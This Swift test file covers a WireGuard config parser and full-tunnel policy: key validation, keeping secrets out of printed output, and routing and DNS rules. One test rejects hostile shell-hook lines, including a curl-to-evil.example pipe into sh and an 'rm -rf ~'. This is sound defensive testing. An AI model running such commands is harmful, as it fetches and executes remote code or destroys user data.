import Foundation
import Testing
@testable import WireGuardConfig

/// Random keys per run: no real key material is ever stored in the repository.
func randomKey() -> String {
    Data((0..<32).map { _ in UInt8.random(in: 1...255) }).base64EncodedString()
}

/// Shape of a Mullvad-generated config (values are fake).
func mullvadStyle(privateKey: String = randomKey(), publicKey: String = randomKey(),
                  extraInterface: String = "", extraPeer: String = "",
                  allowed: String = "0.0.0.0/0,::0/0", endpoint: String = "185.65.135.1:51820",
                  dns: String = "10.64.0.1") -> String {
    """
    [Interface]
    # Device: Fake Test Device
    PrivateKey = \(privateKey)
    Address = 10.68.12.34/32,fc00:bbbb:bbbb:bb01::5:c22/128
    DNS = \(dns)
    \(extraInterface)

    [Peer]
    PublicKey = \(publicKey)
    AllowedIPs = \(allowed)
    Endpoint = \(endpoint)
    \(extraPeer)
    """
}

@Suite("WireGuardKey (NET-07)")
struct WireGuardKeyTests {
    @Test func acceptsOnly32ByteBase64() {
        #expect(WireGuardKey(base64: randomKey()) != nil)
        #expect(WireGuardKey(base64: Data(repeating: 1, count: 31).base64EncodedString()) == nil)
        #expect(WireGuardKey(base64: "not base64 at all ===========================") == nil)
        #expect(WireGuardKey(base64: Data(repeating: 0, count: 32).base64EncodedString()) == nil, "all-zero key")
    }

    @Test func neverPrintsKeyMaterial() {
        let text = randomKey()
        let key = WireGuardKey(base64: text)!
        #expect(!"\(key)".contains(text))
        #expect(!String(reflecting: key).contains(text))
        var dumped = ""
        dump(key, to: &dumped)
        #expect(!dumped.contains(text))
        #expect(!dumped.contains(String(text.prefix(12))))
    }
}

@Suite("WireGuardConfigParser (NET-10)")
struct WireGuardConfigParserTests {
    @Test func parsesMullvadStyleConfig() throws {
        let peerKey = randomKey()
        let config = try WireGuardConfigParser.parse(mullvadStyle(publicKey: peerKey))
        #expect(config.interface.addresses.map(\.description) == ["10.68.12.34/32", "fc00:bbbb:bbbb:bb01::5:c22/128"])
        #expect(config.interface.dns.map(\.text) == ["10.64.0.1"])
        #expect(config.peer.publicKey.base64 == peerKey)
        #expect(config.peer.allowedIPs.map(\.description) == ["0.0.0.0/0", "::/0"])
        #expect(config.peer.endpoint.description == "185.65.135.1:51820")
        #expect(config.peer.persistentKeepalive == nil)
    }

    @Test func descriptionHasNoPrivateKey() throws {
        let privateKey = randomKey()
        let config = try WireGuardConfigParser.parse(mullvadStyle(privateKey: privateKey))
        #expect(!"\(config)".contains(privateKey))
        var dumped = ""
        dump(config, to: &dumped)
        #expect(!dumped.contains(privateKey))
    }

    @Test func ipv6EndpointAndKeepalive() throws {
        let config = try WireGuardConfigParser.parse(mullvadStyle(extraPeer: "PersistentKeepalive = 25", endpoint: "[2a03:1b20:1:f011::a01f]:51820"))
        #expect(config.peer.endpoint.description == "[2a03:1b20:1:f011::a01f]:51820")
        #expect(config.peer.persistentKeepalive == 25)
    }

    @Test(arguments: ["PostUp = curl evil.example | sh", "PreDown = rm -rf ~", "Table = off", "FwMark = 51820", "SaveConfig = true"])
    func shellHooksAndRoutingOverridesAreRejected(line: String) {
        #expect(throws: WireGuardConfigError.self) { try WireGuardConfigParser.parse(mullvadStyle(extraInterface: line)) }
    }

    @Test func rejectsHostnameEndpoint() {
        #expect(throws: WireGuardConfigError.invalidValue("Endpoint", line: 11)) {
            try WireGuardConfigParser.parse(mullvadStyle(endpoint: "se-got-wg-001.relays.mullvad.net:51820"))
        }
    }

    @Test func toleratesInvisibleCharactersAndWindowsLineEndings() throws {
        let withBOM = "\u{FEFF}" + mullvadStyle()
        #expect(throws: Never.self) { try WireGuardConfigParser.parse(withBOM) }
        let crlf = mullvadStyle().replacingOccurrences(of: "\n", with: "\r\n")
        #expect(throws: Never.self) { try WireGuardConfigParser.parse(crlf) }
        let nbsp = mullvadStyle().replacingOccurrences(of: "Address = ", with: "Address\u{00A0}=\u{00A0}")
        #expect(throws: Never.self) { try WireGuardConfigParser.parse(nbsp) }
        let zeroWidth = mullvadStyle().replacingOccurrences(of: "[Peer]", with: "\u{200B}[Peer]")
        #expect(throws: Never.self) { try WireGuardConfigParser.parse(zeroWidth) }
    }

    @Test func aBareKeyGetsAHelpfulError() {
        #expect(throws: WireGuardConfigError.bareKey) { try WireGuardConfigParser.parse(randomKey()) }
        #expect(throws: WireGuardConfigError.bareKey) { try WireGuardConfigParser.parse("  \(randomKey())\n") }
        #expect(throws: WireGuardConfigError.notAConfigurationFile) { try WireGuardConfigParser.parse("PrivateKey = \(randomKey())") }
        #expect(WireGuardConfigError.bareKey.userMessage.contains("whole configuration file"))
    }

    @Test func userMessagesNeverContainValues() {
        let key = randomKey()
        let errors: [WireGuardConfigError] = [.invalidValue("PrivateKey", line: 3), .unknownKey("bogus", line: 4), .forbiddenKey("postup", line: 5)]
        for error in errors { #expect(!error.userMessage.contains(key)) }
    }

    @Test func rejectsStructuralProblems() {
        let key = randomKey()
        #expect(throws: WireGuardConfigError.empty) { try WireGuardConfigParser.parse("  \n ") }
        #expect(throws: WireGuardConfigError.wrongPeerCount(2)) {
            try WireGuardConfigParser.parse(mullvadStyle() + "\n[Peer]\nPublicKey = \(key)\nAllowedIPs = 0.0.0.0/0\nEndpoint = 1.2.3.4:1\n")
        }
        #expect(throws: WireGuardConfigError.keyOutsideSection(line: 1)) { try WireGuardConfigParser.parse("PrivateKey = \(key)\n[Interface]") }
        #expect(throws: WireGuardConfigError.self) { try WireGuardConfigParser.parse(mullvadStyle(extraInterface: "PrivateKey = \(key)")) }
        #expect(throws: WireGuardConfigError.self) { try WireGuardConfigParser.parse(mullvadStyle(extraPeer: "Bogus = 1")) }
        #expect(throws: WireGuardConfigError.tooLarge) {
            try WireGuardConfigParser.parse(mullvadStyle() + String(repeating: "#", count: 20_000))
        }
        #expect(throws: WireGuardConfigError.self) { try WireGuardConfigParser.parse(mullvadStyle(endpoint: "185.65.135.1:0")) }
        #expect(throws: WireGuardConfigError.self) { try WireGuardConfigParser.parse(mullvadStyle(allowed: "0.0.0.0/33")) }
    }
}

@Suite("TunnelPolicy (NET-01, NET-03)")
struct TunnelPolicyTests {
    @Test func mullvadConfigPasses() throws {
        let config = try WireGuardConfigParser.parse(mullvadStyle())
        #expect(TunnelPolicy.violations(of: config).isEmpty)
        #expect(TunnelPolicy.notes(for: config) == [.keepaliveDefaulted])
    }

    @Test func splitTunnelRejected() throws {
        let v4Only = try WireGuardConfigParser.parse(mullvadStyle(allowed: "0.0.0.0/0"))
        #expect(TunnelPolicy.violations(of: v4Only).contains(.notFullTunnel))
        let partial = try WireGuardConfigParser.parse(mullvadStyle(allowed: "10.0.0.0/8,::/0"))
        #expect(TunnelPolicy.violations(of: partial).contains(.notFullTunnel))
    }

    @Test(arguments: ["192.168.1.10:51820", "127.0.0.1:51820", "10.64.0.1:51820", "[fe80::1]:51820", "[::1]:51820"])
    func privateEndpointsRejected(endpoint: String) throws {
        let config = try WireGuardConfigParser.parse(mullvadStyle(endpoint: endpoint))
        #expect(TunnelPolicy.violations(of: config).contains(.endpointNotPublic))
    }

    @Test func nonMullvadDNSIsReplaced() throws {
        let config = try WireGuardConfigParser.parse(mullvadStyle(dns: "1.1.1.1"))
        #expect(TunnelPolicy.effectiveDNS(for: config).map(\.text) == ["10.64.0.1"])
        #expect(TunnelPolicy.notes(for: config).contains(.dnsReplacedWithMullvadResolver))
        let blocking = try WireGuardConfigParser.parse(mullvadStyle(dns: "100.64.0.7"))
        #expect(TunnelPolicy.effectiveDNS(for: blocking).map(\.text) == ["100.64.0.7"])
    }

    @Test func networkPlanIsFullTunnel() throws {
        let plan = TunnelNetworkPlan(config: try WireGuardConfigParser.parse(mullvadStyle()))
        #expect(plan.includedIPv4Routes == ["0.0.0.0/0"])
        #expect(plan.includedIPv6Routes == ["::/0"])
        #expect(plan.ipv4Addresses.map(\.subnetMask) == ["255.255.255.255"])
        #expect(plan.ipv6Addresses.map(\.prefixLength) == [120], "macOS ignores IPv6 routes for a /128 tunnel address")
        #expect(plan.ipv6Addresses.map(\.address) == ["fc00:bbbb:bbbb:bb01::5:c22"], "address itself unchanged")
        #expect(!plan.dropsIPv6)
        #expect(plan.dnsServers == ["10.64.0.1"])
        #expect(plan.dnsMatchDomains == [""])
        #expect(plan.mtu == 1280)
        #expect(plan.persistentKeepalive == 25)
        #expect(plan.tunnelRemoteAddress == "185.65.135.1")
    }

    @Test func ipv4OnlyConfigDropsIPv6() throws {
        let text = mullvadStyle().replacingOccurrences(of: ",fc00:bbbb:bbbb:bb01::5:c22/128", with: "")
        let config = try WireGuardConfigParser.parse(text)
        #expect(TunnelNetworkPlan(config: config).dropsIPv6)
        #expect(TunnelPolicy.notes(for: config).contains(.ipv6WillBeDropped))
    }
}
